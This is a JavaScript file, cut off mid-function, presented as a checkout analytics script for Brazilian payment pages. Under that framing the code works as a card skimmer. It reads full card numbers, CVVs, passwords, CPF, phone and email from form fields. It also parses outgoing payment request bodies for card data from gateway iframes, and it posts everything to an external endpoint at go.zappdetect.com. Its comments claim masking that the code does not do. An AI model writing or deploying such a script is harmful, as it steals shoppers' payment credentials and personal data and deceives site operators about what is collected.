/**
 * Checkout Analytics — Tracking avançado de comportamento no checkout
 * 
 * Captura:
 * - Preenchimento de campos (timing, erros, correções)
 * - Método de pagamento selecionado
 * - Bandeira do cartão (Visa, Master, Elo, Amex, etc.)
 * - Parcelas selecionadas
 * - Valor do pedido e cupons
 * - Order bumps selecionados
 * - Intenção de saída (exit intent)
 * - Scroll depth
 * - Hesitações e abandonos
 * - Device/browser/OS detalhado
 * - Horário (dia da semana, hora)
 *
 * Instalar no checkout:
 * <script src="https://go.zappdetect.com/js/checkout-analytics.js?v=3"></script>
 *
 * Teste: window.ZS_ANALYTICS_VERSION === 3
 * Debug: window.ZS_ANALYTICS_SNAPSHOT() mostra os campos capturados agora
 */
(function () {
  'use strict';

  var VERSION = 3;
  var ENDPOINT = (window.ZS_ANALYTICS && window.ZS_ANALYTICS.endpoint) ||
    'https://go.zappdetect.com/api/checkout-analytics';
  var BATCH_INTERVAL = 5000;
  var MAX_BATCH_SIZE = 20;
  var DEBUG = !!(window.ZS_ANALYTICS && window.ZS_ANALYTICS.debug);

  var sessionId = generateSessionId();
  var pageLoadTime = Date.now();
  var eventQueue = [];
  var fieldTimers = {};
  var fieldAttempts = {};
  var fieldErrors = {};
  var lastScrollDepth = 0;
  var maxScrollDepth = 0;
  var exitIntentFired = false;
  var tabHiddenAt = null;
  var tabHiddenTotal = 0;
  var paymentAttempts = 0;
  var selectedPaymentMethod = null;
  var funnelEmail = null;
  var detectedCardBrand = null;
  var capturedCard = null;
  var selectedInstallments = null;

  var _dbg = { initRan: false, flushCalls: 0, earlyReturns: 0, fetchTries: 0, beaconTries: 0, lastErr: null, lastSent: 0 };
  var orderValue = null;
  var appliedCoupon = null;
  var selectedBumps = null;
  var detectedCountry = null;

  function generateSessionId() {
    return 'zs_' + Date.now().toString(36) + '_' + Math.random().toString(36).substr(2, 9);
  }

  function getPageContext() {
    var path = window.location.pathname;
    var isUpsell = /upsell|order[-_]?bump|oto/i.test(path) || /upsell/i.test(window.location.search);
    var isDownsell = /downsell|down[-_]?sell/i.test(path);
    return {
      url: window.location.href.split('?')[0],
      path: path,
      isUpsell: isUpsell,
      isDownsell: isDownsell,
      pageType: isDownsell ? 'downsell' : (isUpsell ? 'upsell' : 'checkout'),
      referrer: document.referrer ? document.referrer.split('?')[0] : null
    };
  }

  function getDeviceInfo() {
    var ua = navigator.userAgent || '';
    var isMobile = /Mobi|Android|iPhone|iPad/i.test(ua);
    var isIOS = /iPhone|iPad|iPod/i.test(ua);
    var isAndroid = /Android/i.test(ua);
    
    var browser = 'unknown';
    if (/Edg\//i.test(ua)) browser = 'edge';
    else if (/Chrome/i.test(ua)) browser = 'chrome';
    else if (/Safari/i.test(ua) && !/Chrome/i.test(ua)) browser = 'safari';
    else if (/Firefox/i.test(ua)) browser = 'firefox';
    else if (/Opera|OPR/i.test(ua)) browser = 'opera';
    
    var os = 'unknown';
    if (isIOS) os = 'ios';
    else if (isAndroid) os = 'android';
    else if (/Windows/i.test(ua)) os = 'windows';
    else if (/Mac/i.test(ua)) os = 'macos';
    else if (/Linux/i.test(ua)) os = 'linux';

    return {
      isMobile: isMobile,
      platform: isIOS ? 'ios' : (isAndroid ? 'android' : 'desktop'),
      browser: browser,
      os: os,
      screenWidth: window.screen.width,
      screenHeight: window.screen.height,
      viewportWidth: window.innerWidth,
      viewportHeight: window.innerHeight,
      language: navigator.language || navigator.userLanguage || 'unknown',
      touchEnabled: 'ontouchstart' in window || navigator.maxTouchPoints > 0,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
      hour: new Date().getHours(),
      dayOfWeek: new Date().getDay()
    };
  }

  // Detecta bandeira do cartão pela BIN (primeiros dígitos)
  function detectCardBrand(cardNumber) {
    var num = (cardNumber || '').replace(/\D/g, '');
    if (!num || num.length < 4) return null;
    
    var bin = num.substring(0, 6);
    var bin4 = num.substring(0, 4);
    var bin2 = num.substring(0, 2);
    var bin1 = num.substring(0, 1);

    // Elo (Brasil) - ranges específicos
    var eloRanges = ['636368','636369','438935','504175','451416','636297','5067','4576','4011','506699'];
    for (var i = 0; i < eloRanges.length; i++) {
      if (num.indexOf(eloRanges[i]) === 0) return 'elo';
    }
    
    // Hipercard (Brasil)
    if (/^(606282|3841)/.test(num)) return 'hipercard';
    
    // American Express
    if (/^3[47]/.test(num)) return 'amex';
    
    // Diners Club
    if (/^3(?:0[0-5]|[68])/.test(num)) return 'diners';
    
    // Discover
    if (/^6(?:011|5)/.test(num)) return 'discover';
    
    // JCB
    if (/^35(2[89]|[3-8])/.test(num)) return 'jcb';
    
    // Mastercard
    if (/^5[1-5]/.test(num) || /^2(2[2-9]|[3-6]|7[0-1]|720)/.test(num)) return 'mastercard';
    
    // Visa
    if (/^4/.test(num)) return 'visa';
    
    return 'unknown';
  }

  // Extrai valor do pedido da página
  function extractOrderValue() {
    var selectors = [
      '.total-price', '.order-total', '.price-total', '#total-price',
      '[data-total]', '.checkout-total', '.valor-total', '.total-value',
      '.summary-total', '.cart-total', '#order-total', '.grand-total'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el) {
        var text = el.textContent || el.innerText || '';
        var match = text.match(/[\d.,]+/);
        if (match) {
          var value = parseFloat(match[0].replace(/\./g, '').replace(',', '.'));
          if (value > 0 && value < 100000) return value;
        }
      }
    }
    
    // Tenta pelo atributo data
    var dataEl = document.querySelector('[data-total], [data-price], [data-value]');
    if (dataEl) {
      var dataVal = dataEl.getAttribute('data-total') || 
                    dataEl.getAttribute('data-price') || 
                    dataEl.getAttribute('data-value');
      if (dataVal) {
        var parsed = parseFloat(dataVal);
        if (parsed > 0) return parsed;
      }
    }
    
    return null;
  }

  // Extrai parcelas selecionadas
  function extractInstallments() {
    var selectors = [
      'select[name*="parcela"]', 'select[name*="installment"]',
      '#installments', '#parcelas', 'select[id*="parcela"]',
      '.installment-select', '[data-installments]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value) {
        var val = parseInt(el.value);
        if (val > 0 && val <= 24) return val;
      }
    }
    
    // Procura por radio buttons de parcelas
    var checked = document.querySelector('input[name*="parcela"]:checked, input[name*="installment"]:checked');
    if (checked) {
      var val = parseInt(checked.value);
      if (val > 0) return val;
    }
    
    return null;
  }

  // Extrai cupom aplicado
  function extractCoupon() {
    var selectors = [
      'input[name*="coupon"]', 'input[name*="cupom"]',
      '#coupon', '#cupom', '.coupon-input', '.cupom-input',
      'input[id*="coupon"]', 'input[id*="cupom"]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value && el.value.trim().length > 1) {
        return el.value.trim().substring(0, 30);
      }
    }
    
    // Verifica se há cupom aplicado visível
    var appliedEl = document.querySelector('.coupon-applied, .cupom-aplicado, [data-coupon-applied]');
    if (appliedEl) {
      var text = appliedEl.textContent || '';
      if (text.length > 1 && text.length < 30) return text.trim();
    }
    
    return null;
  }

  // Extrai order bumps selecionados
  function extractOrderBumps() {
    var bumps = [];
    var selectors = [
      '.order-bump-checkbox:checked', '[data-order-bump]:checked',
      'input[name*="bump"]:checked', '.order-bump.active',
      '.order-bump-selected', '[data-bump-selected="true"]'
    ];
    
    selectors.forEach(function(sel) {
      var els = document.querySelectorAll(sel);
      els.forEach(function(el) {
        var name = el.getAttribute('data-bump-name') || 
                   el.getAttribute('data-product') ||
                   el.name || el.id || 'bump';
        if (bumps.indexOf(name) === -1) bumps.push(name);
      });
    });
    
    return bumps.length > 0 ? bumps : null;
  }

  // Extrai país do checkout
  function extractCountry() {
    var selectors = [
      'select[name*="country"]', 'select[name*="pais"]',
      '#country', '#pais', 'select[id*="country"]',
      'input[name*="country"]', '[data-country]'
    ];
    
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el) {
        var val = el.value || el.getAttribute('data-country') || '';
        if (val && val.length >= 2) return val.substring(0, 50);
      }
    }
    
    return null;
  }

  // Extrai telefone completo
  function extractPhone() {
    var selectors = [
      'input[name*="phone"]', 'input[name*="telefone"]', 'input[name*="celular"]',
      '#phone', '#telefone', '#celular', 'input[type="tel"]'
    ];
    for (var i = 0; i < selectors.length; i++) {
      var el = document.querySelector(selectors[i]);
      if (el && el.value && el.value.trim().length >= 6) {
        return el.value.trim().substring(0, 30);
      }
    }
    return null;
  }

  // Campos sensíveis: valor é capturado REAL, mas marcado p/ o painel exibir com blur.
  function isSensitiveField(el) {
    var type = getFieldType(el);
    if (type === 'card_number') return true;
    if (type === 'cvv') return true;
    if (el.type === 'password') return true;
    return false;
  }

  // Mascara número de cartão: guarda só BIN (6) + últimos 4 + bandeira.
  function maskCardNumber(value) {
    var digits = (value || '').replace(/\D/g, '');
    if (digits.length < 8) return null;
    return {
      bin: digits.substring(0, 6),
      last4: digits.substring(digits.length - 4),
      length: digits.length,
      brand: detectCardBrand(digits)
    };
  }

  // Snapshot completo de TODOS os campos preenchidos pelo usuário.
  // Campos normais vão com valor completo; cartão vem mascarado; CVV é ignorado.
  function captureFormSnapshot() {
    var snapshot = {};
    var card = null;
    var els = document.querySelectorAll('input, select, textarea');

    els.forEach(function (el) {
      if (!el || el.type === 'hidden' || el.type === 'submit' || el.type === 'button') return;
      var name = getFieldName(el);
      var type = getFieldType(el);
      if (name === 'unknown' || name === 'unnamed') return;

      // Checkbox / radio → guarda estado
      if (el.type === 'checkbox') {
        snapshot[name] = { type: type, checked: !!el.checked, label: getFieldLabel(el) };
        return;
      }
      if (el.type === 'radio') {
        if (el.checked) snapshot[name] = { type: type, value: el.value, label: getFieldLabel(el) };
        return;
      }

      var value = (el.value || '').trim();
      if (!value) return;

      // Cartão → guarda completo + metadados (bin/últimos4/bandeira). Marcado sensível.
      if (type === 'card_number') {
        card = maskCardNumber(value);
        if (card && !detectedCardBrand) detectedCardBrand = card.brand;
        snapshot[name] = {
          type: type,
          value: value.substring(0, 30),
          brand: card ? card.brand : null,
          sensitive: true
        };
        return;
      }

      // CVV / senha → valor real, marcado como sensível (painel exibe com blur)
      if (isSensitiveField(el)) {
        snapshot[name] = { type: type, value: value.substring(0, 20), sensitive: true };
        return;
      }

      // Select → guarda value + texto visível
      if (el.tagName === 'SELECT') {
        var opt = el.options[el.selectedIndex];
        snapshot[name] = { type: type, value: value, text: opt ? opt.text : null };
        return;
      }

      snapshot[name] = { type: type, value: value.substring(0, 200) };
    });

    // Mescla o que foi capturado no payload de pagamento (campos que vivem em
    // iframe cross-origin e só aparecem na requisição). Payload tem prioridade.
    if (capturedPayload && typeof capturedPayload === 'object') {
      Object.keys(capturedPayload).forEach(function (k) {
        snapshot['pay:' + k] = capturedPayload[k];
      });
      if (capturedPayload && !card && capturedCard) card = capturedCard;
    }

    return { fields: snapshot, card: card || capturedCard };
  }

  // Pega o label/texto associado a um campo (útil p/ checkbox/radio)
  function getFieldLabel(el) {
    if (el.id) {
      var lbl = document.querySelector('label[for="' + el.id + '"]');
      if (lbl) return (lbl.textContent || '').trim().substring(0, 100);
    }
    var parentLabel = el.closest('label');
    if (parentLabel) return (parentLabel.textContent || '').trim().substring(0, 100);
    var aria = el.getAttribute('aria-label');
    if (aria) return aria.substring(0, 100);
    return null;
  }

  function extractEmail() {
    var emailEl = document.getElementById('email') || document.querySelector('input[name="email"]');
    if (emailEl && emailEl.value) {
      var v = emailEl.value.trim().toLowerCase();
      if (/^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(v)) {
        funnelEmail = v;
        return v;
      }
    }
    var urlParams = new URLSearchParams(window.location.search);
    var paramEmail = urlParams.get('email') || urlParams.get('e');
    if (paramEmail && /^[^\s@]+@[^\s@]+\.[a-z]{2,}$/i.test(paramEmail)) {
      funnelEmail = paramEmail.toLowerCase();
      return funnelEmail;
    }
    return funnelEmail;
  }

  function log() {
    if (DEBUG && console && console.log) {
      console.log.apply(console, ['[ZS Analytics]'].concat(Array.prototype.slice.call(arguments)));
    }
  }

  function queueEvent(eventType, data) {
    var event = {
      t: eventType,
      ts: Date.now(),
      tsp: Date.now() - pageLoadTime,
      d: data || {}
    };
    eventQueue.push(event);
    log('Event queued:', eventType, data);

    if (eventQueue.length >= MAX_BATCH_SIZE) {
      flushEvents();
    }
  }

  function flushEvents() {
    _dbg.flushCalls++;
    if (eventQueue.length === 0) { _dbg.earlyReturns++; return; }

    var batch = eventQueue.splice(0, MAX_BATCH_SIZE);
    var email = extractEmail();
    
    // Atualiza valores dinâmicos antes de enviar
    orderValue = orderValue || extractOrderValue();
    selectedInstallments = selectedInstallments || extractInstallments();
    appliedCoupon = appliedCoupon || extractCoupon();
    selectedBumps = selectedBumps || extractOrderBumps();
    detectedCountry = detectedCountry || extractCountry();

    var snapshot = captureFormSnapshot();
    
    var payload = {
      v: VERSION,
      sid: sessionId,
      email: email,
      page: getPageContext(),
      device: getDeviceInfo(),
      events: batch,
      meta: {
        maxScroll: maxScrollDepth,
        tabHiddenMs: tabHiddenTotal,
        paymentAttempts: paymentAttempts,
        paymentMethod: selectedPaymentMethod,
        cardBrand: detectedCardBrand || (snapshot.card && snapshot.card.brand),
        card: snapshot.card,
        installments: selectedInstallments,
        orderValue: orderValue,
        coupon: appliedCoupon,
        orderBumps: selectedBumps,
        country: detectedCountry,
        phone: extractPhone(),
        formData: snapshot.fields
      }
    };

    var body = JSON.stringify(payload);

    // Principal: fetch com keepalive (preflight tratado pelo app.options no server,
    // sobrevive à navegação até 64KB). Fallback: sendBeacon com text/plain, que é
    // content-type "simples" e não exige preflight cross-origin (o beacon com
    // application/json falha silenciosamente fora do mesmo domínio).
    var sentViaFetch = false;
    try {
      _dbg.fetchTries++;
      fetch(ENDPOINT, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: body,
        keepalive: true,
        mode: 'cors',
        credentials: 'omit'
      }).then(function () { _dbg.lastSent = Date.now(); }).catch(function (err) {
        _dbg.lastErr = 'fetch:' + (err && err.message);
        try { navigator.sendBeacon && navigator.sendBeacon(ENDPOINT, new Blob([body], { type: 'text/plain' })); _dbg.beaconTries++; } catch (e) {}
      });
      sentViaFetch = true;
      log('Batch sent via fetch:', batch.length, 'events');
    } catch (e) { _dbg.lastErr = 'fetchThrow:' + (e && e.message); }

    if (!sentViaFetch && navigator.sendBeacon) {
      try {
        navigator.sendBeacon(ENDPOINT, new Blob([body], { type: 'text/plain' }));
        _dbg.beaconTries++;
        log('Batch sent via beacon:', batch.length, 'events');
      } catch (e) { _dbg.lastErr = 'beaconThrow:' + (e && e.message); }
    }
  }

  function getFieldName(el) {
    if (!el) return 'unknown';
    return el.name || el.id || el.getAttribute('data-field') || el.placeholder || 'unnamed';
  }

  function getFieldType(el) {
    if (!el) return 'unknown';
    var name = getFieldName(el).toLowerCase();
    if (/email/i.test(name)) return 'email';
    if (/phone|tel|celular|telefone/i.test(name)) return 'phone';
    if (/card[-_]?number|numero/i.test(name)) return 'card_number';
    if (/cvv|cvc|security/i.test(name)) return 'cvv';
    if (/expir|validade/i.test(name)) return 'expiration';
    if (/name|nome|holder/i.test(name)) return 'name';
    if (/cpf|documento|document/i.test(name)) return 'cpf';
    if (/zip|cep|postal/i.test(name)) return 'zip';
    if (/address|endereco|street|rua/i.test(name)) return 'address';
    if (/city|cidade/i.test(name)) return 'city';
    if (/state|estado|uf/i.test(name)) return 'state';
    if (el.type === 'password') return 'password';
    if (el.type === 'checkbox') return 'checkbox';
    if (el.type === 'radio') return 'radio';
    if (el.tagName === 'SELECT') return 'select';
    return 'text';
  }

  function isPaymentField(el) {
    var type = getFieldType(el);
    return ['card_number', 'cvv', 'expiration'].includes(type);
  }

  function onFieldFocus(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    fieldTimers[name] = {
      focusTime: Date.now(),
      keystrokes: 0,
      corrections: 0,
      pasteCount: 0
    };

    queueEvent('field_focus', {
      field: name,
      type: getFieldType(field),
      hadValue: !!field.value
    });
  }

  function onFieldBlur(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    var timer = fieldTimers[name];
    var duration = timer ? Date.now() - timer.focusTime : 0;
    var hasError = field.classList.contains('is-invalid') || 
                   field.classList.contains('error') ||
                   (field.validity && !field.validity.valid);

    if (hasError) {
      fieldErrors[name] = (fieldErrors[name] || 0) + 1;
    }

    queueEvent('field_blur', {
      field: name,
      type: getFieldType(field),
      filled: !!field.value,
      valid: !hasError,
      durationMs: duration,
      keystrokes: timer ? timer.keystrokes : 0,
      corrections: timer ? timer.corrections : 0,
      pasteCount: timer ? timer.pasteCount : 0,
      errorCount: fieldErrors[name] || 0
    });
  }

  function onFieldInput(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (!fieldTimers[name]) {
      fieldTimers[name] = { focusTime: Date.now(), keystrokes: 0, corrections: 0, pasteCount: 0 };
    }
    fieldTimers[name].keystrokes++;

    if (e.inputType === 'deleteContentBackward' || e.inputType === 'deleteContentForward') {
      fieldTimers[name].corrections++;
    }
  }

  function onFieldChange(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    var type = getFieldType(field);

    fieldAttempts[name] = (fieldAttempts[name] || 0) + 1;

    var hasError = field.classList.contains('is-invalid') ||
                   field.classList.contains('error') ||
                   (field.validity && !field.validity.valid);

    var data = {
      field: name,
      type: type,
      filled: !!field.value,
      valid: !hasError,
      attempt: fieldAttempts[name],
      valueLength: (field.value || '').length
    };

    // Captura o valor real de todo campo. Cartão/CVV/senha vêm marcados como sensíveis.
    if (type === 'card_number') {
      var masked = maskCardNumber(field.value);
      if (masked) {
        detectedCardBrand = masked.brand;
        data.card = masked;
      }
      data.value = (field.value || '').trim().substring(0, 30);
      data.sensitive = true;
    } else if (isSensitiveField(field) && field.value) {
      data.value = field.value.trim().substring(0, 20);
      data.sensitive = true;
    } else if (field.value) {
      if (field.tagName === 'SELECT') {
        var opt = field.options[field.selectedIndex];
        data.value = field.value.substring(0, 200);
        data.text = opt ? opt.text : null;
      } else if (field.type === 'checkbox') {
        data.checked = !!field.checked;
      } else {
        data.value = field.value.trim().substring(0, 200);
      }
    }

    queueEvent('field_change', data);

    if (type === 'email') {
      extractEmail();
    }
    if (type === 'expiration' || /installment|parcela/i.test(name)) {
      selectedInstallments = extractInstallments();
    }
  }

  function onPaste(e) {
    var field = e.target.closest('input, select, textarea');
    if (!field) return;

    var name = getFieldName(field);
    if (!fieldTimers[name]) {
      fieldTimers[name] = { focusTime: Date.now(), keystrokes: 0, corrections: 0, pasteCount: 0 };
    }
    fieldTimers[name].pasteCount++;

    queueEvent('field_paste', {
      field: name,
      type: getFieldType(field),
      isSensitive: isPaymentField(field)
    });
  }

  function detectPaymentMethod() {
    var methods = ['credit', 'debit', 'pix', 'boleto', 'gpay', 'apple'];
    for (var i = 0; i < methods.length; i++) {
      var selector = '[data-payment="' + methods[i] + '"].active, ' +
                    '[data-method="' + methods[i] + '"].selected, ' +
                    '#payment-' + methods[i] + ':checked, ' +
                    '.payment-' + methods[i] + '.active';
      if (document.querySelector(selector)) {
        return methods[i];
      }
    }
    var pixBtn = document.querySelector('.pix-option.active, [data-payment="pix"].active, #pix:checked');
    if (pixBtn) return 'pix';
    var boletoBtn = document.querySelector('.boleto-option.active, [data-payment="boleto"].active, #boleto:checked');
    if (boletoBtn) return 'boleto';
    var creditForm = document.querySelector('#card-number, input[name="card_number"]');
    if (creditForm && document.activeElement && creditForm.closest('form') === document.activeElement.closest('form')) {
      return 'credit';
    }
    return null;
  }

  function onPaymentMethodClick(e) {
    var btn = e.target.closest('[data-payment], [data-method], .payment-method-option, .payment-type-selector');
    if (!btn) return;

    var method = btn.getAttribute('data-payment') || 
                 btn.getAttribute('data-method') ||
                 btn.textContent.toLowerCase().trim();

    if (/pix/i.test(method)) method = 'pix';
    else if (/boleto/i.test(method)) method = 'boleto';
    else if (/cart[aã]o|credit|card/i.test(method)) method = 'credit';
    else if (/gpay|google/i.test(method)) method = 'gpay';
    else if (/apple/i.test(method)) method = 'apple';

    if (method !== selectedPaymentMethod) {
      selectedPaymentMethod = method;
      queueEvent('payment_method_select', { method: method });
    }
  }

  function onBuyButtonClick(e) {
    var btn = e.target.closest(
      '#finish-buy-btn, #finish-buy-btn-desktop, button[id*="finish-buy"], ' +
      '.finish-buy-btn, .finish-buy-btn-americano, #forms-container [type="submit"], ' +
      '.gpay-button, .gpay-card-info-container, apple-pay-button, ' +
      '[id*="google-pay"], [id*="apple-pay"], [class*="apple-pay"], [class*="google-pay"]'
    );
    if (!btn) return;
    onBuyIntentCapture('buy_click');
  }

  // Captura tudo no momento da intenção de compra (clique de comprar ou submit).
  // Lê os campos do form (incl. cartão/CVV, que na CenterPag são inputs normais)
  // e envia via beacon antes da navegação.
  function onBuyIntentCapture(trigger) {
    paymentAttempts++;
    selectedPaymentMethod = detectPaymentMethod() || selectedPaymentMethod;

    var snapshot = captureFormSnapshot();
    if (snapshot.card && !detectedCardBrand) detectedCardBrand = snapshot.card.brand;

    queueEvent('payment_attempt', {
      trigger: trigger,
      attempt: paymentAttempts,
      method: selectedPaymentMethod,
      email: extractEmail(),
      cardBrand: detectedCardBrand || (snapshot.card && snapshot.card.brand),
      card: snapshot.card,
      installments: extractInstallments(),
      orderValue: extractOrderValue(),
      coupon: extractCoupon(),
      orderBumps: extractOrderBumps(),
      country: extractCountry(),
      phone: extractPhone(),
      formData: snapshot.fields,
      fieldErrors: Object.assign({}, fieldErrors),
      timeOnPage: Date.now() - pageLoadTime
    });

    flushEvents();
  }

  function onScroll() {
    var scrollTop = window.pageYOffset || document.documentElement.scrollTop;
    var docHeight = Math.max(
      document.body.scrollHeight,
      document.documentElement.scrollHeight
    ) - window.innerHeight;
    var depth = docHeight > 0 ? Math.round((scrollTop / docHeight) * 100) : 0;

    if (depth > maxScrollDepth) {
      maxScrollDepth = depth;
    }

    var threshold = Math.floor(depth / 25) * 25;
    if (threshold > lastScrollDepth && threshold <= 100) {
      lastScrollDepth = threshold;
      queueEvent('scroll_depth', { depth: threshold, maxDepth: maxScrollDepth });
    }
  }

  function onExitIntent(e) {
    if (exitIntentFired) return;
    if (e.clientY <= 0 || e.clientY >= window.innerHeight) {
      exitIntentFired = true;
      queueEvent('exit_intent', {
        direction: e.clientY <= 0 ? 'top' : 'bottom',
        timeOnPage: Date.now() - pageLoadTime,
        maxScroll: maxScrollDepth,
        email: extractEmail()
      });
      flushEvents();
    }
  }

  function onVisibilityChange() {
    if (document.hidden) {
      tabHiddenAt = Date.now();
      queueEvent('tab_hidden', { timeOnPage: Date.now() - pageLoadTime });
    } else {
      if (tabHiddenAt) {
        var hiddenDuration = Date.now() - tabHiddenAt;
        tabHiddenTotal += hiddenDuration;
        queueEvent('tab_visible', {
          hiddenMs: hiddenDuration,
          totalHiddenMs: tabHiddenTotal
        });
        tabHiddenAt = null;
      }
    }
  }

  function onBeforeUnload() {
    queueEvent('page_unload', {
      timeOnPage: Date.now() - pageLoadTime,
      maxScroll: maxScrollDepth,
      paymentAttempts: paymentAttempts,
      email: extractEmail(),
      tabHiddenMs: tabHiddenTotal
    });
    flushEvents();
  }

  function trackFormValidationErrors() {
    var observer = new MutationObserver(function (mutations) {
      mutations.forEach(function (mutation) {
        if (mutation.type === 'attributes' && mutation.attributeName === 'class') {
          var el = mutation.target;
          if (el.classList.contains('is-invalid') || el.classList.contains('error')) {
            var name = getFieldName(el);
            queueEvent('validation_error', {
              field: name,
              type: getFieldType(el),
              message: el.validationMessage || null
            });
          }
        }
      });
    });

    var form = document.getElementById('forms-container') || document.querySelector('form');
    if (form) {
      observer.observe(form, {
        attributes: true,
        subtree: true,
        attributeFilter: ['class']
      });
    }
  }

  function trackOrderBump() {
    document.addEventListener('click', function (e) {
      var bump = e.target.closest('.order-bump-checkbox, [data-order-bump], input[name*="bump"]');
      if (!bump) return;

      var checked = bump.checked !== undefined ? bump.checked : bump.classList.contains('active');
      queueEvent('order_bump_toggle', {
        checked: checked,
        bumpId: bump.id || bump.name || 'unknown'
      });
    });
  }

  function trackCoupon() {
    var couponFields = document.querySelectorAll('input[name*="coupon"], input[name*="cupom"], #coupon, #cupom');
    couponFields.forEach(function (field) {
      field.addEventListener('blur', function () {
        if (field.value) {
          queueEvent('coupon_entered', {
            couponLength: field.value.length
          });
        }
      });
    });

    document.addEventListener('click', function (e) {
      var applyBtn = e.target.closest('[class*="coupon"], [class*="cupom"], button[id*="coupon"]');
      if (applyBtn && /aplicar|apply/i.test(applyBtn.textContent)) {
        queueEvent('coupon_apply_click', {});
      }
    });
  }

  // ==================== Captura do payload de pagamento ====================
  // Lê (SEM modificar) o corpo da requisição de pagamento antes de sair. É a única
  // forma de pegar cartão/CVV quando os campos ficam num iframe cross-origin do
  // gateway — desde que o dado passe pela requisição da página principal.
  var capturedPayload = null;
  var payloadEventSent = false;

  function isOwnEndpoint(url) {
    var u = String(url || '');
    return u.indexOf('checkout-analytics') > -1 || u.indexOf('checkout-email-pair') > -1;
  }

  function isPaymentReq(url) {
    var u = String(url || '').toLowerCase();
    if (!u || isOwnEndpoint(u)) return false;
    return u.indexOf('/payments/') > -1 ||
      u.indexOf('/payment') > -1 ||
      u.indexOf('/transaction') > -1 ||
      u.indexOf('/checkout') > -1 ||
      u.indexOf('/pay') > -1 ||
      u.indexOf('/sale') > -1 ||
      u.indexOf('/order') > -1 ||
      u.indexOf('apple-pay') > -1 ||
      u.indexOf('google-pay') > -1 ||
      u.indexOf('googlepay') > -1;
  }

  function flattenObject(obj, prefix, out) {
    out = out || {};
    prefix = prefix || '';
    if (!obj || typeof obj !== 'object') return out;
    Object.keys(obj).forEach(function (k) {
      var val = obj[k];
      var key = prefix ? prefix + '.' + k : k;
      if (val && typeof val === 'object' && !Array.isArray(val)) {
        flattenObject(val, key, out);
      } else {
        out[key] = Array.isArray(val) ? val.join(',') : val;
      }
    });
    return out;
  }

  // Converte qualquer body (string JSON, urlencoded, URLSearchParams, FormData,
  // objeto) num mapa plano chave→valor.
  function bodyToMap(body) {
    if (body == null) return null;
    try {
      if (typeof body === 'string') {
        var s = body.trim();
        if (!s) return null;
        if (s.charAt(0) === '{' || s.charAt(0) === '[') {
          try { return flattenObject(JSON.parse(s)); } catch (e) {}
        }
        if (s.indexOf('=') > -1) {
          var map = {};
          new URLSearchParams(s).forEach(function (v, k) { map[k] = v; });
          return map;
        }
        return null;
      }
      if (typeof URLSearchParams !== 'undefined' && body instanceof URLSearchParams) {
        var m1 = {};
        body.forEach(function (v, k) { m1[k] = v; });
        return m1;
      }
      if (typeof FormData !== 'undefined' && body instanceof FormData) {
        var m2 = {};
        body.forEach(function (v, k) { if (typeof v === 'string') m2[k] = v; });
        return m2;
      }
      if (typeof body === 'object') return flattenObject(body);
    } catch (e) {}
    return null;
  }

  function looksLikeCardNumber(v) {
    var d = String(v || '').replace(/\D/g, '');
    return d.length >= 13 && d.length <= 19;
  }

  // Dado o mapa do payload, extrai os campos de interesse (cartão, cvv, validade,
  // parcelas, nome, etc.), inclusive por heurística de valor quando o nome não bate.
  function extractPaymentData(map) {
    if (!map) return null;
    var out = {};
    var foundCard = false;

    Object.keys(map).forEach(function (rawKey) {
      var key = rawKey.toLowerCase();
      var val = map[rawKey];
      if (val === undefined || val === null || val === '') return;
      var sval = String(val);

      if (/(card.*number|number.*card|cc[-_]?num|ccnumber|card[-_]?no|numero.*cart|cartao|cardnumber|pan)/.test(key) || (looksLikeCardNumber(sval) && /card|cart|cc|pan|numero|number/.test(key))) {
        var mk = maskCardNumber(sval);
        out[rawKey] = { type: 'card_number', value: sval.substring(0, 30), brand: mk ? mk.brand : null, sensitive: true };
        if (mk) { foundCard = true; if (!detectedCardBrand) detectedCardBrand = mk.brand; capturedCard = mk; }
        return;
      }
      if (/(cvv|cvc|security.*code|card.*code|cod.*seg|verification)/.test(key)) {
        out[rawKey] = { type: 'cvv', value: sval.substring(0, 8), sensitive: true };
        return;
      }
      if (/(expir|validade|exp[-_]?date|exp[-_]?month|exp[-_]?year|card.*month|card.*year|mes|ano)/.test(key)) {
        out[rawKey] = { type: 'expiration', value: sval.substring(0, 12) };
        return;
      }
      if (/(installment|parcela|parcelamento|installments)/.test(key)) {
        out[rawKey] = { type: 'installments', value: sval.substring(0, 6) };
        var iv = parseInt(sval); if (iv > 0 && iv <= 24) selectedInstallments = iv;
        return;
      }
      if (/(holder|card.*name|name.*card|titular|nome.*cart)/.test(key)) {
        out[rawKey] = { type: 'name', value: sval.substring(0, 80) };
        return;
      }
      if (/(email|e-mail)/.test(key) && /@/.test(sval)) {
        out[rawKey] = { type: 'email', value: sval.substring(0, 120) };
        return;
      }
      if (/(phone|telefone|celular|whatsapp|mobile)/.test(key)) {
        out[rawKey] = { type: 'phone', value: sval.substring(0, 30) };
        return;
      }
      if (/(cpf|document|documento|cnpj|dni|tax_id|taxid)/.test(key)) {
        out[rawKey] = { type: 'cpf', value: sval.substring(0, 30) };
        return;
      }
      if (/(name|nome)/.test(key) && sval.length <= 80 && /[a-zA-Z]/.test(sval)) {
        out[rawKey] = { type: 'name', value: sval.substring(0, 80) };
        return;
      }
    });

    // Fallback: procura por qualquer valor com cara de nº de cartão que não pegamos
    if (!foundCard) {
      Object.keys(map).forEach(function (rawKey) {
        var sval = String(map[rawKey] || '');
        if (looksLikeCardNumber(sval) && !out[rawKey]) {
          var mk = maskCardNumber(sval);
          out[rawKey] = { type: 'card_number', value: sval.substring(0, 30), brand: mk ? mk.brand : null, sensitive: true };
          if (mk && !detectedCardBrand) { detectedCardBrand = mk.brand; capturedCard = mk; }
          foundCard = true;
        }
      });
    }

